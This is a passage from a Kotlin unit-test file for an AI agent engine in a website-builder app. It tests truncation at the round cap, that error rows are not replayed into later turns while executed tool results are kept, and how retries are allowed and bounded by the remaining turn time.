                    taskClass = TaskClass.CHAT,
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-trunc-cap",
                        userText = "explain everything in detail",
                        persist = false,
                    ),
                )
            }
            assertEquals("truncated", result.finishReason)
            assertEquals(3, result.rounds)
            assertTrue(result.text.contains("Reply cut off"))
            assertEquals(3, bodies.size)
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun errorRowContentNotReplayedButExecutedToolsKept() {
        // Error rows persist as ASSISTANT + isError, so the
        // MessageRole.ERROR drop never caught them: partial plan
        // + "[Error: …]" replayed into later turns. Content must
        // not replay; the tool that really ran still echoes with
        // its result so side effects stay known.
        val script = ConcurrentLinkedQueue<String>()
        script.add(sseText("continuing"))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-err-replay").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
            )
            val history = listOf(
                ChatMessage(
                    id = "u-old", sessionId = "s-err-replay",
                    role = MessageRole.USER, content = "build it",
                ),
                ChatMessage(
                    id = "a-err", sessionId = "s-err-replay",
                    role = MessageRole.ASSISTANT,
                    content = "Plan: secret-plan-text\n\n" +
                        "[Error: provider exploded]",
                    isError = true,
                    toolCalls = listOf(
                        ToolCall(
                            id = "c-old",
                            name = ToolDefs.LIST_FILES,
                            argumentsJson = "{}",
                            status = ToolCallStatus.SUCCEEDED,
                            resultJson = Json.stringify(
                                mapOf("result" to "listed-ok"),
                            ),
                            summary = "list_files",
                            startedAtMs = 1L,
                            finishedAtMs = 2L,
                        ),
                    ),
                ),
                // Error row with no tool calls drops entirely.
                ChatMessage(
                    id = "a-err-2", sessionId = "s-err-replay",
                    role = MessageRole.ASSISTANT,
                    content = "[Error: second failure text]",
                    isError = true,
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-err-replay",
                        userText = "continue the work",
                        history = history,
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", result.finishReason)
            val body = bodies.single()
            assertFalse(body.contains("secret-plan-text"))
            assertFalse(body.contains("provider exploded"))
            assertFalse(body.contains("second failure text"))
            assertTrue(body.contains(ToolDefs.LIST_FILES))
            assertTrue(body.contains("listed-ok"))
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }
}

/** Audit B4/B5: whole-round retry eligibility + deadline bound. */
class AgentEngineRoundRetryAuditTest {

    private fun apiError(status: Int?, body: String = "x") =
        com.farid.websitebuilder.net.ApiException(
            "gemini", "m", status, body,
        )

    @Test
    fun authFailuresNeverWholeRoundRetry() {
        // Router already walked/disabled every key for these.
        assertFalse(AgentEngine.isRoundRetryable(apiError(401)))
        assertFalse(AgentEngine.isRoundRetryable(apiError(403)))
        assertFalse(
            AgentEngine.isRoundRetryable(
                apiError(400, "API key not valid"),
            ),
        )
        assertFalse(AgentEngine.isRoundRetryable(apiError(400)))
        assertFalse(AgentEngine.isRoundRetryable(apiError(404)))
    }

    @Test
    fun transientFailuresStillWholeRoundRetry() {
        assertTrue(AgentEngine.isRoundRetryable(apiError(429)))
        assertTrue(AgentEngine.isRoundRetryable(apiError(408)))
        assertTrue(AgentEngine.isRoundRetryable(apiError(500)))
        assertTrue(AgentEngine.isRoundRetryable(apiError(503)))
        // Transport: no HTTP status, not a local deadline.
        assertTrue(AgentEngine.isRoundRetryable(apiError(null)))
    }

    @Test
    fun roundBudgetDerivesFromRemainingTurnTime() {
        // Full round cap while plenty of turn time remains.
        assertEquals(
            180_000L,
            AgentEngine.boundedRoundDeadlineMs(45L * 60_000L),
        )
        // A retry late in the turn gets only what is left,
        // never a fresh full round budget.
        assertEquals(
            30_000L,
            AgentEngine.boundedRoundDeadlineMs(30_000L),
        )
        assertEquals(0L, AgentEngine.boundedRoundDeadlineMs(0L))
        assertEquals(0L, AgentEngine.boundedRoundDeadlineMs(-5_000L))
    }
}
